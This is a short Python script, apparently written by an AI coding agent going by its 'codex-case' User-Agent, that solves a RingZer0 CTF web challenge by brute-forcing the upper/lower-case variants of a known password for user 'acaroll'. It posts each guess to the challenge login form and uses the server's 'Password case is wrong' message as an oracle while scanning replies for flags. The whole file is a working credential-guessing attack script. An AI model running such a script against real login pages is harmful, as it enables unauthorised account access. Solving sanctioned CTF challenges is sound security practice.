#!/usr/bin/env python3
import html
import itertools
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
LOGIN = "acaroll"
LOWER = "07gk2c"


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(s))).strip()


def variants(s):
    positions = [i for i, ch in enumerate(s) if ch.isalpha()]
    for bits in itertools.product([0, 1], repeat=len(positions)):
        chars = list(s)
        for i, bit in zip(positions, bits):
            chars[i] = chars[i].upper() if bit else chars[i].lower()
        yield "".join(chars)


def login(pw):
    body = urllib.parse.urlencode({"login": "login", "user##login": LOGIN, "user##password": pw}).encode()
    req = urllib.request.Request(BASE, data=body, headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-case/1.0"})
    with urllib.request.urlopen(req, timeout=12) as r:
        text = r.read().decode("utf-8", "replace")
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return c, flags


def main():
    for pw in variants(LOWER):
        c, flags = login(pw)
        bad = "Invalid credentials" in c
        wrong_case = "Password case is wrong" in c
        print(f"TRY {LOGIN}:{pw} invalid={bad} wrong_case={wrong_case} flags={flags}")
        marker = re.search(r"(Hint:[^.]+|FLAG-[A-Za-z0-9_.:-]+|Good[^.]+|Welcome[^.]+)", c)
        if marker:
            print("  marker", marker.group(0))
        if flags or (not bad and not wrong_case):
            print(c[:1500])
            if flags:
                return 0


if __name__ == "__main__":
    sys.exit(main())
